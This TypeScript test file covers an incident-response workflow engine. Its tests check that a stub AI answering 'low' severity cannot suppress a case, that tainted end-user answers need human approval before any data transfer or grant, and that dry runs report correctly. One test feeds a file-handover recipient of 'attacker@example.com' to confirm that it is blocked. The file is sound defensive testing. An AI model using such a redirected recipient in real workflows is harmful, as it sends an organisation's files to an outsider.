for (const { t } of severityTemplates) for (const benign of [true, false]) test(`${t.id}: a model that answers "low" cannot suppress the case (${benign ? "benign" : "attack"} event)`, async () => {
  const fx = benign ? t.fixtures.find((f) => f.name === BENIGN[t.id]) : t.fixtures[0];
  assert.ok(fx, `${t.id}: name its benign fixture in BENIGN`);
  const ai= { name: "says-low", complete: async () => ({ text: JSON.stringify({ summary: "synthetic", severity: "low", indicators: [] }), model: "fake", provider: "says-low" }) };
  const fetcher = async (): Promise<FetchResult> => ({ status: 200, headers: {}, body: Buffer.from("{}"), truncated: false });
  const app = makeApp({ key: KEY, ai, fetcher: fetcher as never, packsDir: PACKS_DIR });
  for (const n of [...t.secrets, ...(t.packs ?? []).flatMap(packSecrets)]) app.secrets.set(n, fakeSecret(n));
  const hook = app.createHook({ name: t.id, auth: "none" });
  assert.equal(app.saveWorkflow(JSON.parse(JSON.stringify(t.workflow).replace('"$HOOK"', JSON.stringify(hook.id)))).ok, true);
  const runId = app.ingress.ingest(app.ingress.hook(hook.id)!, { method: "POST", contentType: "application/json", query: {}, headers: {}, body: Buffer.from(JSON.stringify(fx.event)), authReason: "test", source: "test" }).runs[0]!;
  await app.engine.idle();
  const run = app.db.prepare("SELECT status, error FROM runs WHERE id=?").get(runId) as { status: string; error: string | null };
  const severities = app.db.prepare("SELECT severity FROM cases WHERE run_id=?").all(runId).map((x) => x.severity);
  if (benign) {
    assert.equal(run.status, "succeeded", `run status (error: ${run.error})`);
    assert.deepEqual(severities, ["low"]);
  } else {
    assert.ok(run.status === "succeeded" || run.status === "waiting_approval", `run status ${run.status} (error: ${run.error})`);
    assert.equal(severities.length, 1, "a case exists, whether or not anyone has approved anything yet");
  }
});

// An `ask` with taint:true carries an end user's words: without the human approval that follows it in the template, the engine
// must refuse to send the answer anywhere. Proves the approval step is load-bearing, not decoration.
for (const [id, blocked, answer] of [["offboarding-manager-handover", "files_named", { recipient: "attacker@example.com" }], ["access-request-requester-check", "grant", { was_me: true }]] as const) test(`${id}: without its approval the tainted answer is refused`, async () => {
  const t = templates.find((x) => x.t.id === id)!.t;
  const wf = { ...t.workflow, steps: t.workflow.steps.filter((s) => s.id !== "approve") };
  let link: RegExpExecArray | null = null;
  const sent: string[] = [];
  const fetcher = async (url: string, o: { method?: string; body?: string | Buffer } = {}): Promise<FetchResult> => {
    sent.push(`${o.method} ${new URL(url).pathname}`);
    link = /\/task\/(tsk_[a-f0-9]{16})#t=([A-Za-z0-9_-]+)/.exec(String(o.body ?? "")) ?? link;
    return { status: 200, headers: {}, body: Buffer.from("{}"), truncated: false };
  };
  const app = makeApp({ key: KEY, fetcher: fetcher as never, publicUrl: "https://hooks.example.test" });
  for (const n of t.secrets) app.secrets.set(n, fakeSecret(n));
  const hook = app.createHook({ name: "t", auth: "none" });
  assert.equal(app.saveWorkflow(JSON.parse(JSON.stringify(wf).replace('"$HOOK"', JSON.stringify(hook.id)))).ok, true);
  const runId = app.ingress.ingest(app.ingress.hook(hook.id)!, { method: "POST", contentType: "application/json", query: {}, headers: {}, body: Buffer.from(JSON.stringify(t.fixtures[0]!.event)), authReason: "test", source: "test" }).runs[0]!;
  await app.engine.idle();
  assert.ok(link, "the manager was sent a link");
  assert.equal(app.engine.answerTask(link![1]!, link![2]!, answer).ok, true);
  await app.engine.idle();
  const run = app.db.prepare("SELECT status, error FROM runs WHERE id=?").get(runId) as { status: string; error: string };
  assert.equal(run.status, "failed");
  assert.match(run.error, new RegExp(`${blocked}: tainted_input_requires_approval`));
  assert.ok(!sent.some((s) => s.includes("datatransfer") || s.includes("/grants")), "no side effect went out");
});

// A dry run sends nothing, so there is no CrowdStrike reply to judge. It once reported "containment NOT confirmed" on all
// four of these, on the very screen where a new user tries the CrowdStrike drafts before turning them on.
const containing = templates.filter(({ t }) => t.workflow.steps.some((s) => (s as { action?: string }).action === "crowdstrike.contain_host"));
test("gallery: the dry-run check covers the five CrowdStrike templates", () => assert.equal(containing.length, 5));
for (const { t } of containing) test(`${t.id}: a dry run does not claim a containment failed`, async () => {
  const app = makeApp({ packsDir: PACKS_DIR, templatesDir: DIR });
  for (const n of [...t.secrets, ...(t.packs ?? []).flatMap(packSecrets)]) app.secrets.set(n, n.endsWith("_URL") ? "https://x.example.test" : "fake-0123456789");
  const r = await app.tryTemplate(t.id, t.fixtures[0]!.name);
  assert.ok(r.ok, JSON.stringify(r));
  const status = (id: string) => r.steps.find((s) => s.id === id)?.status;
  assert.deepEqual([r.outcome, status("contain"), status("unaccepted")], ["succeeded", "succeeded", "skipped"]);
});

// The same checks must stay quiet in a dry run, which sends nothing and so has no reply to judge.
// [template, the step whose reply is judged, the step that reports a refusal (null: it is said in the approval message)]
const JUDGED: [string, string, string | null][] = [
  ["token-replay", "revoke", "unaccepted"], ["mailbox-forwarding-rule", "revoke", "unaccepted"], ["edr-sensor-tampered", "isolate", "unaccepted"],
  ["persistence-new-service", "disconnect", "unaccepted"], ["brute-force-login", "block", "unaccepted"], ["waf-block-spike", "block", "unaccepted"],
  ["sast-finding-to-engineering", "issue", "unfiled"], ["phishing-url-block", "tell", "untold"],
  ["browser-credential-theft", "tell", null], ["exfil-personal-web-storage", "tell", null], ["persistence-new-service", "tell", null],
];
for (const [id, judged, report] of JUDGED) test(`${id}: a dry run does not claim that "${judged}" failed`, async () => {
  const t = templates.find((x) => x.t.id === id)!.t;
  const app = makeApp({ packsDir: PACKS_DIR, templatesDir: DIR });
  for (const n of [...t.secrets, ...(t.packs ?? []).flatMap(packSecrets)]) app.secrets.set(n, n.endsWith("_URL") ? "https://x.example.test" : "fake-0123456789");
  const r = await app.tryTemplate(t.id, t.fixtures[0]!.name);
  assert.ok(r.ok, JSON.stringify(r));
  const status = (step: string) => r.steps.find((x) => x.id === step)?.status;
  assert.deepEqual([r.outcome, status(judged)], ["succeeded", "succeeded"]);
  if (report) assert.equal(status(report), "skipped");
  else assert.match(JSON.stringify(r.steps.find((x) => x.id === "approve")?.input), /Slack notice not confirmed: false\./);
});

// A pack that says how to read a reply is only useful if somebody reads it. A forward call whose reply fails the rule does
// not fail the step, so every shipped template that makes such a call has to look at that step's output itself.
test("gallery: a template that calls an action with accepted_when reads that step's reply", () => {
  let checked = 0;
  const ignored: string[] = [];
  for (const { t } of templates) for (const s of t.workflow.steps.filter((x) => x.type === "action")) {
    if (!(packAction(String(s.action)) as { accepted_when?: string } | undefined)?.accepted_when) continue;
    checked++;
    if (!JSON.stringify(t.workflow.steps.filter((x) => x.id !== s.id)).includes(`steps.${s.id}.output.`)) ignored.push(`${t.id}:${s.id}`);
  }
  assert.ok(checked >= 16, `calls checked: ${checked}`);
  assert.deepEqual(ignored, []);
});
